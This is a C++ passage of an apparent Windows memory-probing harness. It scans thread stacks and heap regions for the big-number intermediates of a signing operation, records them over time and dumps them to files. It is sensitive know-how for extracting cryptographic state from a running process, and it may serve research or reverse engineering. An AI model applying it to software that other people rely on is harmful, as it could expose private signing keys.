                                for (int k = 0; k < 256; ++k) {
                                    if (pl[k]) z = false;
                                    if (k > 0 && pl[k]) one = false;
                                }
                                if (z) ++nzero;
                                if (one) ++none;
                            }
                            bool added = false;
                            std::lock_guard<std::mutex> lk(pmu);
                            for (int i = 0; i < 16 && ptrs.size() < PTR_MAX; ++i) {
                                uint64_t q = rb + o + 16 + (uint64_t)i * 272;
                                if (std::find(ptrs.begin(), ptrs.end(), q) == ptrs.end()) {
                                    ptrs.push_back(q); added = true;
                                }
                            }
                            std::fprintf(stderr, "[exp-probe] array found base=0x%llx off=%zu size=%zu zero=%d one=%d ptrs=%zu\n",
                                         (unsigned long long)rb, o, rs, nzero, none, ptrs.size());
                        }
                    }
                }
                a = rb + rs; if (rs == 0) break;
            }
        };
        discover_active_array(true);
        std::fprintf(stderr, "[exp-probe] array seed static=%d\n", seed_count);

        std::thread ptr_sampler([&]() {
            long tries = 0, tbl = 0;
            while (!rec_stop.load(std::memory_order_relaxed)) {
                ++tries;
                std::vector<uint8_t> cbuf;
                if (read_stack_top(caller_hi, MAX_TOP, cbuf)) {
                    BN_CTX* pctx = BN_CTX_new();
                    int64_t rel = 0;
                    if (pctx && find_table_in(cbuf, &rel, pctx)) { ++tbl; }
                    if (pctx) BN_CTX_free(pctx);
                }
                sleep_us_precise(2000);
            }
            std::fprintf(stderr, "[exp-probe] ptr sampler: tries=%ld tbl=%ld ptrs=%zu\\n",
                         tries, tbl, ptrs.size());
        });

        std::thread array_sampler([&]() {
            long scans = 0;
            while (!rec_stop.load(std::memory_order_relaxed)) {
                ++scans;
                discover_active_array(false);
                sleep_us_precise(20000);
            }
            std::fprintf(stderr, "[exp-probe] array sampler: scans=%ld ptrs=%zu\\n", scans, ptrs.size());
        });

        std::thread worker_ptr_sampler;
        if (const char* wp = std::getenv("BBL_WORKER_PTRS"); wp && wp[0]) worker_ptr_sampler = std::thread([&]() {
            long scans = 0, added_total = 0;
            auto valid_heap = [&](uint64_t q) -> bool {
                if (q < 0x10000000000ULL || q >= 0x7ff000000000ULL) return false;
                MEMORY_BASIC_INFORMATION mb{};
                if (!VirtualQuery((LPCVOID)(uintptr_t)q, &mb, sizeof mb)) return false;
                if (mb.State != MEM_COMMIT || !(mb.Type & (MEM_PRIVATE | MEM_MAPPED))) return false;
                if (mb.Protect & (PAGE_GUARD | PAGE_NOACCESS | PAGE_EXECUTE)) return false;
                return true;
            };
            while (!rec_stop.load(std::memory_order_relaxed)) {
                ++scans;
                struct MRange { uint64_t lo, hi; };
                std::vector<MRange> mranges;
                {
                    SYSTEM_INFO mi{}; GetSystemInfo(&mi);
                    uintptr_t a = 0, maxA = (uintptr_t)mi.lpMaximumApplicationAddress;
                    MEMORY_BASIC_INFORMATION mb{};
                    while (a < maxA && VirtualQuery((void*)a, &mb, sizeof mb)) {
                        uintptr_t rb = (uintptr_t)mb.BaseAddress; size_t rs = mb.RegionSize;
                        if (mb.State == MEM_COMMIT && (mb.Type == MEM_PRIVATE || mb.Type == MEM_MAPPED) && rs >= 1048576 && rs <= 64*1024*1024 &&
                            !(mb.Protect & (PAGE_GUARD|PAGE_NOACCESS|PAGE_EXECUTE)) &&
                            (mb.Protect & (PAGE_READWRITE|PAGE_WRITECOPY|PAGE_EXECUTE_READWRITE)))
                            mranges.push_back({rb, rb + rs});
                        a = rb + rs; if (rs == 0) break;
                    }
                }
                auto in_mapped = [&](uint64_t q) -> bool {
                    for (const auto& r : mranges) if (q >= r.lo && q < r.hi) return true;
                    return false;
                };
                const auto& cur_stacks = stacks;
                std::unordered_set<uint64_t> cand_q;
                for (const auto& st : cur_stacks) {
                    std::vector<uint8_t> sbuf;
                    if (!read_stack_top(st.hi, MAX_TOP, sbuf)) continue;
                    for (size_t off = 0; off + 8 <= sbuf.size(); off += 8) {
                        uint64_t q = 0; std::memcpy(&q, sbuf.data() + off, 8);
                        if (in_mapped(q)) cand_q.insert(q);
                    }
                }
                std::unordered_set<uint64_t> cand_q2;
                for (uint64_t q : cand_q) {
                    std::array<uint8_t,256> b{};
                    if (!safe_copy(b.data(), (const void*)(uintptr_t)q, 256)) continue;
                    for (int k = 0; k < 32; ++k) {
                        uint64_t q2 = 0; std::memcpy(&q2, b.data() + k*8, 8);
                        if (q2 < 16 || !in_mapped(q2)) continue;
                        std::array<uint8_t,16> h{};
                        if (!safe_copy(h.data(), (const void*)(uintptr_t)(q2 - 16), 16)) continue;
                        if (h[13] >= 16 || h[14] != 0 || (h[15] & 0xE0) != 0x80) continue;
                        cand_q2.insert(q2);
                    }
                }
                {
                    std::lock_guard<std::mutex> lk(pmu);
                    for (uint64_t q2 : cand_q2) {
                        if (ptrs.size() >= PTR_MAX) break;
                        if (std::find(ptrs.begin(), ptrs.end(), q2) == ptrs.end()) {
                            ptrs.push_back(q2);
                            ++added_total;
                        }
                    }
                }
                if (scans == 1 || scans % 100 == 0)
                    std::fprintf(stderr, "[exp-probe] worker ptr scan=%ld mapped=%zu stacks=%zu q=%zu q2=%zu ptrs=%zu\\n",
                                 scans, mranges.size(), cur_stacks.size(), cand_q.size(), cand_q2.size(), ptrs.size());
                sleep_us_precise(10000);
            }
            std::fprintf(stderr, "[exp-probe] worker ptr sampler: scans=%ld added=%ld ptrs=%zu\\n",
                         scans, added_total, ptrs.size());
        });

        if (const char* ascan = std::getenv("BBL_SCAN_ARRAYS"); ascan && ascan[0]) {
            SYSTEM_INFO mi{}; GetSystemInfo(&mi);
            uintptr_t a = 0, maxA = (uintptr_t)mi.lpMaximumApplicationAddress;
            MEMORY_BASIC_INFORMATION mbi{};
            int regs = 0, arrays = 0, ones_recs = 0;
            while (a < maxA && VirtualQuery((void*)a, &mbi, sizeof mbi)) {
                uintptr_t rb = (uintptr_t)mbi.BaseAddress; size_t rs = mbi.RegionSize;
                bool rp = mbi.State == MEM_COMMIT && !(mbi.Protect & (PAGE_GUARD|PAGE_NOACCESS)) &&
                          (mbi.Protect & (PAGE_READONLY|PAGE_READWRITE|PAGE_WRITECOPY|PAGE_EXECUTE_READ|PAGE_EXECUTE_READWRITE));
                if (rp && rs >= 4096 && rs <= (size_t)2*1024*1024 && mbi.Type == MEM_PRIVATE) {
                    std::vector<uint8_t> rb_buf(rs);
                    if (safe_copy(rb_buf.data(), (void*)rb, rs)) {
                        ++regs;
                        for (size_t o = 0; o + 16 + 4*272 <= rs; o += 4) {
                            const uint8_t* h = rb_buf.data() + o;
                            if (h[13] != 0 || h[14] != 0 || (h[15] != 0x80 && h[15] != 0x90)) continue;
                            bool chain = true;
                            for (int k = 1; k < 4; ++k) {
                                const uint8_t* hh = rb_buf.data() + o + (size_t)k*272;
                                if (hh[13] != (uint8_t)k || hh[14] != 0 || (hh[15] != 0x80 && hh[15] != 0x90)) { chain=false; break; }
                            }
                            if (!chain) continue;
                            ++arrays;
                            std::fprintf(stderr, "[exp-probe] array base=0x%llx off=%zu region=0x%llx\n",
                                         (unsigned long long)rb, o, (unsigned long long)rb);
                            int idx = 0;
                            for (size_t ro = o; ro + 16 + 256 <= rs; ro += 272, ++idx) {
                                const uint8_t* hh = rb_buf.data() + ro;
                                if (hh[13] != (uint8_t)idx || hh[14] != 0 || (hh[15] != 0x80 && hh[15] != 0x90)) break;
                                const uint8_t* pl = rb_buf.data() + ro + 16;
                                if (pl[0] == 1) {
                                    bool zero = true;
                                    for (int k = 1; k < 256; ++k) if (pl[k]) { zero=false; break; }
                                    if (zero) {
                                        ++ones_recs;
                                        std::fprintf(stderr, "[exp-probe] array one rec=%d addr=0x%llx\n",
                                                     idx, (unsigned long long)(rb + ro + 16));
                                    }
                                }
                            }
                        }
                    }
                }
                a = rb + rs; if (rs == 0) break;
            }
            std::fprintf(stderr, "[exp-probe] array scan: regions=%d arrays=%d ones=%d\n", regs, arrays, ones_recs);
        }

        trig_paused.store(false, std::memory_order_relaxed);

        std::vector<uint8_t> sign_snap;
        int64_t sign_tbl_rel = 0;
        uint32_t sign_cursor = 0;
        auto mt0 = std::chrono::steady_clock::now();
        long mtries = 0, mvalid = 0;
        bool saw_incomplete = false;
        while (std::chrono::duration_cast<std::chrono::milliseconds>(
                   std::chrono::steady_clock::now() - mt0).count() < 6000) {
            std::vector<uint8_t> buf;
            ++mtries;
            if (read_stack_top(caller_hi, MAX_TOP, buf)) {
                int64_t rel = 0;
                if (find_table_in(buf, &rel, bnctx)) {
                    ++mvalid;
                    size_t n = buf.size(), st = n + rel, db = st + 0x1000;
                    int complete = 0;
                    if (db + 10 * 0x120 <= n) {
                        for (int j = 0; j < 10; ++j) {
                            const uint8_t* sl = buf.data() + db + (size_t)j * 0x120;
                            uint32_t lo = 0, hi_ = 0, cnt = 0;
                            std::memcpy(&lo, sl + 0x10, 4); std::memcpy(&hi_, sl + 0x14, 4); std::memcpy(&cnt, sl + 0x118, 4);
                            bool nz = false; for (int k = 0; k < 256; ++k) if (sl[0x18 + k]) { nz = true; break; }
                            if (lo < 10 && (hi_ == 128 || hi_ == 512) && cnt == 1 && nz) ++complete;
                        }
                    }
                    if (complete < 10) saw_incomplete = true;
                    if (complete == 10 && saw_incomplete) {
                        sign_snap = buf; sign_tbl_rel = rel;
                        sign_cursor = frame_cursor.load(std::memory_order_relaxed);
                        std::fprintf(stderr, "[exp-probe] sign completion captured: tbl_rel=%lld cursor=%u frames=%zu ptrs=%zu\\n",
                                     (long long)rel, sign_cursor, hframes.size(), ptrs.size());
                        break;
                    }
                }
            }
            sleep_us_precise(300);
        }
        // Allow the workers to finish writing their final accumulator values.
        std::this_thread::sleep_for(std::chrono::milliseconds(250));
        rec_stop.store(true, std::memory_order_relaxed);
        trig_paused.store(true, std::memory_order_relaxed);
        recorder.join();
        ptr_sampler.join();
        array_sampler.join();
        if (worker_ptr_sampler.joinable()) worker_ptr_sampler.join();
        std::fprintf(stderr, "[exp-probe] sign scan done: tries=%ld valid=%ld frames=%zu cursor=%u snap=%zu ptrs=%zu\\n",
                     mtries, mvalid, hframes.size(), sign_cursor, sign_snap.size(), ptrs.size());
        std::vector<uint64_t> phase2_addrs;

        // Where are this sign's descriptor finals in memory?  Useful when the
        // heap record arena moves between signs.
        if (!sign_snap.empty() && N) {
            size_t sn = sign_snap.size();
            int64_t sr = sign_tbl_rel;
            size_t sst = (size_t)((int64_t)sn + sr);
            std::vector<std::vector<uint8_t>> sfinals;
            if (sst + 0x1000 + 10 * 0x120 <= sn) {
                for (int j = 0; j < 10; ++j) {
                    const uint8_t* sl = sign_snap.data() + sst + 0x1000 + (size_t)j * 0x120;
                    sfinals.emplace_back(sl + 0x18, sl + 0x118);
                }
            }
            {
                std::vector<uint64_t> cand_ptrs;
                auto in_stack_range = [&](uint64_t q) {
                    for (const auto& st : stacks) if (q >= st.lo && q < st.hi) return true;
                    return false;
                };
                for (size_t off = 0; off + 8 <= sign_snap.size(); off += 8) {
                    uint64_t q = 0; std::memcpy(&q, sign_snap.data() + off, 8);
                    if (q < 0x10000000000ULL || q >= 0x7ff000000000ULL) continue;
                    if (in_stack_range(q)) continue;
                    MEMORY_BASIC_INFORMATION mbi{};
                    if (!VirtualQuery((LPCVOID)(uintptr_t)q, &mbi, sizeof mbi)) continue;
                    if (mbi.State != MEM_COMMIT || !(mbi.Type & (MEM_PRIVATE | MEM_MAPPED))) continue;
                    if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) continue;
                    if (mbi.Protect & PAGE_EXECUTE) continue;
                    if (std::find(cand_ptrs.begin(), cand_ptrs.end(), q) == cand_ptrs.end())
                        cand_ptrs.push_back(q);
                }
                std::fprintf(stderr, "[exp-probe] caller heap pointers=%zu\n", cand_ptrs.size());
                for (uint64_t q : cand_ptrs) {
                    MEMORY_BASIC_INFORMATION mbi{};
                    VirtualQuery((LPCVOID)(uintptr_t)q, &mbi, sizeof mbi);
                    std::array<uint8_t,256> buf{}; buf.fill(0);
                    safe_copy(buf.data(), (const void*)(uintptr_t)q, 256);
                    int bits = 0;
                    for (int bi = 255; bi >= 0; --bi) if (buf[bi]) {
                        int v = buf[bi], bb = 0; while (v) { v >>= 1; ++bb; }
                        bits = bi * 8 + bb; break;
                    }
                    int mj = -1; bool mbe = false;
                    for (size_t j = 0; j < sfinals.size(); ++j) {
                        if (std::memcmp(buf.data(), sfinals[j].data(), 256) == 0) { mj = (int)j; mbe = false; break; }
                        std::vector<uint8_t> rev(sfinals[j].rbegin(), sfinals[j].rend());
                        if (std::memcmp(buf.data(), rev.data(), 256) == 0) { mj = (int)j; mbe = true; break; }
                    }
                    std::fprintf(stderr, "[exp-probe]  ptr=0x%llx region=0x%llx off=%llu LEbits=%d head=%02x%02x%02x%02x finalmatch=%d%s\n",
                                 (unsigned long long)q,
                                 (unsigned long long)(uintptr_t)mbi.BaseAddress,
                                 (unsigned long long)(q - (uintptr_t)mbi.BaseAddress),
                                 bits, buf[0],buf[1],buf[2],buf[3], mj, mj>=0 ? (mbe ? " BE" : " LE") : "");
                }
            }
            std::vector<StackInfo> cur_stacks;
            for (const auto& t : enumerate_thread_stacks())
                if (t.ok && t.stack.size >= 4096) cur_stacks.push_back({t.stack.lo, t.stack.hi, t.stack.size});
            std::vector<std::pair<uintptr_t,size_t>> sf_ranges;
            std::fprintf(stderr, "[exp-probe] sign-final current stacks=%zu\n", cur_stacks.size());
            for (const auto& st : cur_stacks) {
                std::vector<uint8_t> sbuf;
                if (!read_stack_top(st.hi, MAX_TOP, sbuf)) continue;
                int sh = 0; std::vector<std::pair<int,size_t>> shits;
                for (size_t off = 0; off + 256 <= sbuf.size(); off += 4) {
                    for (size_t j = 0; j < sfinals.size(); ++j) {
                        std::vector<uint8_t> rev(sfinals[j].rbegin(), sfinals[j].rend());
                        if (std::memcmp(sbuf.data()+off, sfinals[j].data(), 256)==0 ||
                            std::memcmp(sbuf.data()+off, rev.data(), 256)==0) {
                            ++sh; shits.emplace_back((int)j, off);
                        }
                    }
                }
                if (sh) {
                    std::fprintf(stderr, "[exp-probe] sign-final stack hi=0x%llx size=%zu matches=%d",
                                 (unsigned long long)st.hi, sbuf.size(), sh);
                    for (size_t k = 0; k < shits.size() && k < 12; ++k)
                        std::fprintf(stderr, " slot=%d rel=%lld", shits[k].first,
                                     (long long)((int64_t)shits[k].second - (int64_t)sbuf.size()));
                    std::fprintf(stderr, "\n");
                }
            }
            SYSTEM_INFO mi{}; GetSystemInfo(&mi);
            uintptr_t a = 0, maxA = (uintptr_t)mi.lpMaximumApplicationAddress;
            MEMORY_BASIC_INFORMATION mbi{};
            while (a < maxA && VirtualQuery((void*)a, &mbi, sizeof mbi)) {
                uintptr_t rb = (uintptr_t)mbi.BaseAddress; size_t rs = mbi.RegionSize;
                bool rp = mbi.State == MEM_COMMIT && !(mbi.Protect & (PAGE_GUARD|PAGE_NOACCESS)) &&
                          (mbi.Protect & (PAGE_READONLY|PAGE_READWRITE|PAGE_WRITECOPY|PAGE_EXECUTE_READ|PAGE_EXECUTE_READWRITE));
                bool in_caller = (rb <= caller_hi && rb + rs >= caller_hi - 0x5000);
                if (rp && !in_caller && rs >= 256 && rs <= (size_t)256*1024*1024) {
                    std::vector<uint8_t> rbuf(rs);
                    if (safe_copy(rbuf.data(), (void*)rb, rs)) {
                        int rm = 0; std::vector<uint32_t> ro;
                        std::vector<std::vector<uint32_t>> ro_slot(sfinals.size());
                        for (size_t j = 0; j < sfinals.size(); ++j) {
                            const auto& f = sfinals[j];
                            std::vector<uint8_t> rev(f.rbegin(), f.rend());
                            for (size_t off = 0; off + 256 <= rs; off += 4) {
                                if (std::memcmp(rbuf.data()+off, f.data(), 256)==0) { ++rm; ro.push_back((uint32_t)off); ro_slot[j].push_back((uint32_t)off); }
                                else if (std::memcmp(rbuf.data()+off, rev.data(), 256)==0) { ++rm; ro.push_back((uint32_t)off); ro_slot[j].push_back((uint32_t)off); }
                            }
                        }
                        if (rm) {
                            std::sort(ro.begin(), ro.end()); ro.erase(std::unique(ro.begin(), ro.end()), ro.end());
                            std::fprintf(stderr, "[exp-probe] sign-final region base=0x%llx size=%zu matches=%d unique=%zu firstoff=%u type=0x%x prot=0x%x\n",
                                         (unsigned long long)rb, rs, rm, ro.size(), ro.empty()?0u:ro.front(), (unsigned)mbi.Type, (unsigned)mbi.Protect);
                            sf_ranges.emplace_back(rb, rs);
                            {
                                int cap = 12;
                                if (const char* sc = std::getenv("BBL_PHASE2_SLOT_CAP"); sc && sc[0]) cap = std::atoi(sc);
                                if (cap < 1) cap = 1;
                                static int slot_seed_added[10] = {};
                                for (size_t j = 0; j < ro_slot.size() && j < 10; ++j) {
                                    std::vector<uint32_t> rsj = ro_slot[j];
                                    std::sort(rsj.begin(), rsj.end());
                                    rsj.erase(std::unique(rsj.begin(), rsj.end()), rsj.end());
                                    for (uint32_t off : rsj) {
                                        if (slot_seed_added[j] >= cap) break;
                                        uint64_t addr = rb + off;
                                        bool on_stack = false;
                                        for (const auto& cs : cur_stacks)
                                            if (addr >= cs.lo && addr < cs.hi) { on_stack = true; break; }
                                        if (on_stack) continue;
                                        phase2_addrs.push_back(addr);
                                        ++slot_seed_added[j];
                                    }
                                }
                            }
                            if (const char* dp = std::getenv("BBL_EXP_SF_DUMP"); dp && dp[0] && rs <= 2*1024*1024) {
                                static int sf_idx = 0;
                                char fp[512];
                                std::snprintf(fp, sizeof fp, "%s_sfinal_%d.bin", dp, sf_idx++);
                                if (FILE* sf = std::fopen(fp, "wb")) {
                                    std::fwrite(rbuf.data(), 1, rs, sf); std::fclose(sf);
                                    std::fprintf(stderr, "[exp-probe] dumped sign-final region -> %s\n", fp);
                                }
                            }
                        }
                    }
                }
                a = rb + rs; if (rs == 0) break;
            }
            int stack_ptr_hits = 0;
            for (const auto& st : cur_stacks) {
                std::vector<uint8_t> sbuf;
                if (!read_stack_top(st.hi, MAX_TOP, sbuf)) continue;
                for (size_t off = 0; off + 8 <= sbuf.size(); off += 8) {
                    uint64_t q = 0; std::memcpy(&q, sbuf.data() + off, 8);
                    for (const auto& rg : sf_ranges) {
                        if (q >= rg.first && q < rg.first + rg.second) {
                            ++stack_ptr_hits;
                            std::fprintf(stderr, "[exp-probe] stack ptr stack_hi=0x%llx rel=%lld q=0x%llx sfbase=0x%llx sfo=%llu\n",
                                         (unsigned long long)st.hi,
                                         (long long)((int64_t)off - (int64_t)sbuf.size()),
                                         (unsigned long long)q,
                                         (unsigned long long)rg.first,
                                         (unsigned long long)(q - rg.first));
                            break;
                        }
                    }
                }
            }
            std::fprintf(stderr, "[exp-probe] stack ptr hits=%d\n", stack_ptr_hits);
            auto final_match = [&](const std::array<uint8_t,256>& b) -> int {
                for (size_t j = 0; j < sfinals.size(); ++j) {
                    if (std::memcmp(b.data(), sfinals[j].data(), 256) == 0) return (int)j;
                    std::vector<uint8_t> rev(sfinals[j].rbegin(), sfinals[j].rend());
                    if (std::memcmp(b.data(), rev.data(), 256) == 0) return (int)j;
                }
                return -1;
            };
            auto valid_heap = [&](uint64_t q) -> bool {
                if (q < 0x10000000000ULL || q >= 0x7ff000000000ULL) return false;
                MEMORY_BASIC_INFORMATION mb{};
                if (!VirtualQuery((LPCVOID)(uintptr_t)q, &mb, sizeof mb)) return false;
                if (mb.State != MEM_COMMIT || !(mb.Type & (MEM_PRIVATE | MEM_MAPPED))) return false;
                if (mb.Protect & (PAGE_GUARD | PAGE_NOACCESS | PAGE_EXECUTE)) return false;
                return true;
            };
            int d1hits = 0, d2hits = 0, d1logged = 0, d2logged = 0;
            for (const auto& st : cur_stacks) {
                std::vector<uint8_t> sbuf;
                if (!read_stack_top(st.hi, MAX_TOP, sbuf)) continue;
                for (size_t off = 0; off + 8 <= sbuf.size(); off += 8) {
                    uint64_t q = 0; std::memcpy(&q, sbuf.data() + off, 8);
                    if (!valid_heap(q)) continue;
                    std::array<uint8_t,256> b{};
                    if (!safe_copy(b.data(), (const void*)(uintptr_t)q, 256)) continue;
                    int mj = final_match(b);
                    if (mj >= 0) {
                        ++d1hits;
                        if (d1logged++ < 30)
                            std::fprintf(stderr, "[exp-probe] worker final depth1 stack_hi=0x%llx rel=%lld q=0x%llx slot=%d\n",
                                         (unsigned long long)st.hi, (long long)((int64_t)off - (int64_t)sbuf.size()),
                                         (unsigned long long)q, mj);
                        continue;
                    }
                    std::array<uint8_t,4096> qb{};
                    if (!safe_copy(qb.data(), (const void*)(uintptr_t)q,4096)) continue;
                    for (int k = 0; k < 512; ++k) {
                        uint64_t q2 = 0; std::memcpy(&q2, qb.data() + k*8, 8);
                        if (!valid_heap(q2)) continue;
                        std::array<uint8_t,256> b2{};
                        if (!safe_copy(b2.data(), (const void*)(uintptr_t)q2, 256)) continue;
                        int mj2 = final_match(b2);
                        if (mj2 >= 0) {
                            ++d2hits;
                            if (std::find(phase2_addrs.begin(), phase2_addrs.end(), q2) == phase2_addrs.end())
                                phase2_addrs.push_back(q2);
                            if (d2logged++ < 30)
                                std::fprintf(stderr, "[exp-probe] worker final depth2 stack_hi=0x%llx rel=%lld q=0x%llx q2=0x%llx slot=%d\n",
                                             (unsigned long long)st.hi, (long long)((int64_t)off - (int64_t)sbuf.size()),
                                             (unsigned long long)q, (unsigned long long)q2, mj2);
                        }
                    }
                }
            }
            std::fprintf(stderr, "[exp-probe] worker final ptr hits depth1=%d depth2=%d\n", d1hits, d2hits);
        }

        if (const char* dp = std::getenv("BBL_EXP_DUMP"); dp && dp[0] && !hframes.empty()) {
            // Keep only pointer slots whose contents ever change.
            std::vector<size_t> changing;
            for (size_t k = 0; k < PTR_MAX && k < ptrs.size(); ++k) {
                bool ch = false;
                for (size_t i = 1; i < hframes.size() && !ch; ++i)
                    if (hframes[i][k] != hframes[i-1][k]) ch = true;
                if (ch) changing.push_back(k);
            }
            std::string hp = std::string(dp) + "_signdata.bin";
            if (FILE* hf = std::fopen(hp.c_str(), "wb")) {
                uint32_t magic = 0x53494744; // 'SIGD'
                uint32_t np = (uint32_t)ptrs.size();
                uint32_t nc = (uint32_t)changing.size();
                uint32_t nf = (uint32_t)hframes.size();
                uint32_t snap_len = (uint32_t)sign_snap.size();
                int64_t tbl_rel = sign_tbl_rel;
                std::fwrite(&magic, 1, 4, hf);
                std::fwrite(&np, 1, 4, hf);
                std::fwrite(&nc, 1, 4, hf);
                std::fwrite(&nf, 1, 4, hf);
                std::fwrite(&sign_cursor, 1, 4, hf);
                std::fwrite(&snap_len, 1, 4, hf);
                std::fwrite(&tbl_rel, 1, 8, hf);
                for (uint32_t i = 0; i < np; ++i) std::fwrite(&ptrs[i], 1, 8, hf);
                for (size_t k : changing) { uint32_t kk = (uint32_t)k; std::fwrite(&kk, 1, 4, hf); }
                for (const auto& vf : hframes)
                    for (size_t k : changing) std::fwrite(vf[k].data(), 1, 256, hf);
                if (snap_len) std::fwrite(sign_snap.data(), 1, snap_len, hf);
                std::fclose(hf);
                std::fprintf(stderr, "[exp-probe] dumped sign data -> %s (ptrs=%u changing=%u frames=%u snap=%u)\n",
                             hp.c_str(), np, nc, nf, snap_len);
            }
            std::string cp = std::string(dp) + "_completecaller.bin";
            if (FILE* cf = std::fopen(cp.c_str(), "wb")) {
                if (!sign_snap.empty()) std::fwrite(sign_snap.data(), 1, sign_snap.size(), cf);
                std::fclose(cf);
            }
        }
    if (const char* p2 = std::getenv("BBL_PHASE2"); p2 && p2[0] && !phase2_addrs.empty()) {
        if (!sign_snap.empty()) {
            size_t sn = sign_snap.size(), sst = (size_t)((int64_t)sn + sign_tbl_rel);
            std::vector<std::vector<uint8_t>> sf;
            if (sst + 0x1000 + 10 * 0x120 <= sn)
                for (int j = 0; j < 10; ++j) {
                    const uint8_t* sl = sign_snap.data() + sst + 0x1000 + (size_t)j * 0x120;
                    sf.emplace_back(sl + 0x18, sl + 0x118);
                }
            for (uint64_t q : ptrs) {
                std::array<uint8_t,256> buf{};
                if (!safe_copy(buf.data(), (const void*)(uintptr_t)q, 256)) continue;
                for (const auto& f : sf) {
                    std::vector<uint8_t> rev(f.rbegin(), f.rend());
                    if (std::memcmp(buf.data(), f.data(), 256) == 0 || std::memcmp(buf.data(), rev.data(), 256) == 0) {
                        if (std::find(phase2_addrs.begin(), phase2_addrs.end(), q) == phase2_addrs.end())
                            phase2_addrs.push_back(q);
                        break;
                    }
                }
            }
        }
        std::fprintf(stderr, "[exp-probe] phase2_addrs=%zu\n", phase2_addrs.size());
        std::vector<uint64_t> p2list;
        int expand = 0;
        if (const char* pe = std::getenv("BBL_PHASE2_EXPAND"); pe && pe[0]) expand = std::atoi(pe);
        if (expand < 0) expand = 0;
        if (expand > 128) expand = 128;
        for (uint64_t q : phase2_addrs) {
            for (int d = -expand; d <= expand; ++d) {
                uint64_t qq = q + (int64_t)d * 272;
                if (std::find(p2list.begin(), p2list.end(), qq) == p2list.end()) p2list.push_back(qq);
            }
        }
        if (const char* p2all = std::getenv("BBL_PHASE2_ALL"); p2all && p2all[0]) {
            std::lock_guard<std::mutex> lk(pmu);
            for (uint64_t q : ptrs) {
                if (std::find(p2list.begin(), p2list.end(), q) == p2list.end()) p2list.push_back(q);
            }
        }
        {
            std::lock_guard<std::mutex> lk(pmu);
            ptrs.clear();
            for (uint64_t q : p2list) { if (ptrs.size() < PTR_MAX) ptrs.push_back(q); }
            std::fprintf(stderr, "[exp-probe] phase2 ptrs=%zu\n", ptrs.size());
            for (size_t i = 0; i < ptrs.size() && i < 40; ++i)
                std::fprintf(stderr, "[exp-probe] phase2 ptr[%zu]=0x%llx\n", i, (unsigned long long)ptrs[i]);
        }
        hframes.clear();
        frame_cursor.store(0, std::memory_order_relaxed);
        rec_stop.store(false, std::memory_order_relaxed);
        std::thread rec2([&]() {
            while (!rec_stop.load(std::memory_order_relaxed) && hframes.size() < FRAME_MAX) {
                std::vector<uint64_t> ap;
                { std::lock_guard<std::mutex> lk(pmu); ap = ptrs; }
                PFrame vals(PTR_MAX);
                for (auto& v : vals) v.fill(0);
                for (size_t k = 0; k < ap.size() && k < PTR_MAX; ++k)
                    safe_copy(vals[k].data(), (const void*)(uintptr_t)ap[k], 256);
                hframes.push_back(std::move(vals));
                frame_cursor.store((uint32_t)hframes.size(), std::memory_order_relaxed);
                sleep_us_precise(300);
            }
            rec_stop.store(true, std::memory_order_relaxed);
        });
        auto get_finals = [&](const std::vector<uint8_t>& snp, int64_t rel) {
            std::vector<std::vector<uint8_t>> out;
            if (snp.empty()) return out;
            size_t n = snp.size(), st = (size_t)((int64_t)n + rel), db = st + 0x1000;
            if (db + 10 * 0x120 > n) return out;
            for (int j = 0; j < 10; ++j) {
                const uint8_t* sl = snp.data() + db + (size_t)j * 0x120;
                out.emplace_back(sl + 0x18, sl + 0x118);
            }
            return out;
        };
        auto oldf = get_finals(sign_snap, sign_tbl_rel);
        trig_paused.store(false, std::memory_order_relaxed);
        std::vector<uint8_t> sign_snap2; int64_t sign_tbl_rel2 = 0; uint32_t sign_cursor2 = 0;
        auto mt20 = std::chrono::steady_clock::now();
        bool saw_incomplete = false; long mtries2 = 0;
        while (std::chrono::duration_cast<std::chrono::milliseconds>(
                   std::chrono::steady_clock::now() - mt20).count() < 6000) {
            std::vector<uint8_t> buf; ++mtries2;
            if (read_stack_top(caller_hi, MAX_TOP, buf)) {
                int64_t rel = 0;
                if (find_table_in(buf, &rel, bnctx)) {
                    size_t n = buf.size(), st = (size_t)((int64_t)n + rel), db = st + 0x1000;
                    int complete = 0; std::vector<std::vector<uint8_t>> curf;
                    if (db + 10 * 0x120 <= n) {
                        for (int j = 0; j < 10; ++j) {
                            const uint8_t* sl = buf.data() + db + (size_t)j * 0x120;
                            uint32_t lo = 0, hi_ = 0, cnt = 0;
                            std::memcpy(&lo, sl + 0x10, 4); std::memcpy(&hi_, sl + 0x14, 4); std::memcpy(&cnt, sl + 0x118, 4);
                            bool nz = false; for (int k = 0; k < 256; ++k) if (sl[0x18 + k]) { nz = true; break; }
                            if (lo < 10 && (hi_ == 128 || hi_ == 512) && cnt == 1 && nz) ++complete;
                            curf.emplace_back(sl + 0x18, sl + 0x118);
                        }
                    }
                    if (complete < 10) saw_incomplete = true;
                    if (complete == 10 && saw_incomplete) {
                        bool differs = oldf.empty();
                        for (size_t j = 0; j < oldf.size() && j < curf.size(); ++j)
                            if (oldf[j] != curf[j]) { differs = true; break; }
                        if (differs) {
                            sign_snap2 = buf; sign_tbl_rel2 = rel;
                            sign_cursor2 = frame_cursor.load(std::memory_order_relaxed);
                            std::fprintf(stderr, "[exp-probe] phase2 completion captured: tbl_rel=%lld cursor=%u frames=%zu ptrs=%zu\n",
                                         (long long)rel, sign_cursor2, hframes.size(), ptrs.size());
                            break;
                        }
                    }
                }
            }
            sleep_us_precise(300);
        }
        rec_stop.store(true, std::memory_order_relaxed);
        trig_paused.store(true, std::memory_order_relaxed);
        rec2.join();
        std::fprintf(stderr, "[exp-probe] phase2 scan done: tries=%ld frames=%zu cursor=%u snap=%zu ptrs=%zu\n",
                     mtries2, hframes.size(), sign_cursor2, sign_snap2.size(), ptrs.size());
        if (const char* dp = std::getenv("BBL_EXP_DUMP"); dp && dp[0] && !hframes.empty()) {
            std::string hp = std::string(dp) + "_signdata2.bin";
            if (FILE* hf = std::fopen(hp.c_str(), "wb")) {
                uint32_t magic = 0x53494744, np = (uint32_t)ptrs.size(), nc = (uint32_t)ptrs.size();
                uint32_t nf = (uint32_t)hframes.size(), snap_len = (uint32_t)sign_snap2.size();
                int64_t tbl_rel = sign_tbl_rel2;
                std::fwrite(&magic, 1, 4, hf); std::fwrite(&np, 1, 4, hf); std::fwrite(&nc, 1, 4, hf);
                std::fwrite(&nf, 1, 4, hf); std::fwrite(&sign_cursor2, 1, 4, hf); std::fwrite(&snap_len, 1, 4, hf);
                std::fwrite(&tbl_rel, 1, 8, hf);
